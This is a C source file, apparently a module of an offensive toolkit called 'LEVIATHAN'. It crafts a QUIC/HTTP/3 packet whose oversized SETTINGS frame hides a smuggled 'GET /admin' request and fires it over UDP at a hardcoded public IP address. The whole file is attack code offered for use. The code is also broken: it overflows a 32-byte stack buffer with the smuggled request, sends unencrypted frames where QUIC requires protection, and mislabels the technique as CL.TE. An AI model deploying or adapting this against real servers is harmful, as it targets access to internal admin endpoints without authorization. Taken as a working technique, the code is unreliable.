/*
 * LEVIATHAN — HTTP/3 REQUEST SMUGGLING
 *
 * Smuggles requests via HTTP/3 frame length manipulation.
 * HTTP/3 runs over QUIC and uses variable-length frame encoding.
 *
 * Math:
 *   HTTP/3 frame: [type: varint] [length: varint] [payload]
 *   Attack: craft a frame whose length covers the NEXT frame,
 *   making the parser treat the next frame as payload of this one.
 *   CL.TE desync: if one proxy parses by length and another by frame
 *   boundary, they disagree → request desync.
 */

#include "../include/advanced.h"
#include <winsock2.h>
#include <ws2tcpip.h>

#pragma comment(lib, "ws2_32.lib")

/* HTTP/3 frame types */
#define H3_FRAME_DATA       0x00
#define H3_FRAME_HEADERS    0x01
#define H3_FRAME_SETTINGS   0x04
#define H3_FRAME_GOAWAY     0x07

static u32 h3_encode_varint(u64 val, u8 *out) {
    if (val <= 63) { out[0] = (u8)val; return 1; }
    if (val <= 16383) { out[0] = 0x40 | (u8)(val >> 8); out[1] = (u8)val; return 2; }
    if (val <= 0x3FFFFFFF) {
        out[0] = 0x80; out[1] = (u8)(val >> 16);
        out[2] = (u8)(val >> 8); out[3] = (u8)val;
        return 4;
    }
    out[0] = 0xC0 | (u8)(val >> 56);
    for (int i = 7; i > 0; i--) out[8 - i] = (u8)(val >> ((i - 1) * 8));
    return 8;
}

void ad_http3_smuggle(void) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) { WSACleanup(); return; }

    struct sockaddr_in target = {0};
    target.sin_family = AF_INET;
    target.sin_port = htons(443);
    inet_pton(AF_INET, "142.250.0.1", &target.sin_addr);

    /* Build a QUIC Initial with an HTTP/3 smuggled frame */
    u8 packet[1200];
    memset(packet, 0, sizeof(packet));

    /* QUIC Long Header (Initial) */
    packet[0] = 0xC0;
    packet[1] = 0x00; packet[2] = 0x00; packet[3] = 0x00; packet[4] = 0x01;
    packet[5] = 8;  /* DCID length */
    memset(packet + 6, 0xBB, 8);  /* DCID */
    packet[14] = 0;  /* SCID length */
    packet[15] = 0;  /* Token length */

    /* Payload length */
    u32 payload_offset = 17;
    u8 vi[8];
    u32 vi_len = h3_encode_varint(1000, vi);  /* large payload length */
    memcpy(packet + payload_offset, vi, vi_len);
    payload_offset += vi_len;

    /* Packet number */
    packet[payload_offset] = 1;
    payload_offset++;

    /* HTTP/3 SETTINGS frame */
    u8 settings_frame[32];
    u32 sf_pos = 0;
    settings_frame[sf_pos++] = H3_FRAME_SETTINGS;  /* type */
    /* Length: intentionally TOO LARGE — covers the next frame */
    /* This causes the parser to consume the next frame as settings data */
    u32 smuggled_len = 500;
    vi_len = h3_encode_varint(smuggled_len, vi);
    memcpy(settings_frame + sf_pos, vi, vi_len);
    sf_pos += vi_len;

    /* "Settings" data that's actually a smuggled HEADERS frame */
    settings_frame[sf_pos++] = H3_FRAME_HEADERS;  /* smuggled frame type */
    vi_len = h3_encode_varint(100, vi);
    memcpy(settings_frame + sf_pos, vi, vi_len);
    sf_pos += vi_len;

    /* Smuggled request headers (as fake settings data) */
    const char *smuggled_request =
        "GET /admin HTTP/3\r\nHost: internal.target\r\n\r\n";
    memcpy(settings_frame + sf_pos, smuggled_request, strlen(smuggled_request));
    sf_pos += (u32)strlen(smuggled_request);

    memcpy(packet + payload_offset, settings_frame, sf_pos);
    payload_offset += sf_pos;

    /* Send the smuggled packet */
    sendto(sock, (char*)packet, payload_offset, 0,
           (struct sockaddr*)&target, sizeof(target));

    closesocket(sock);
    WSACleanup();
    g_state.mod_count++;
}
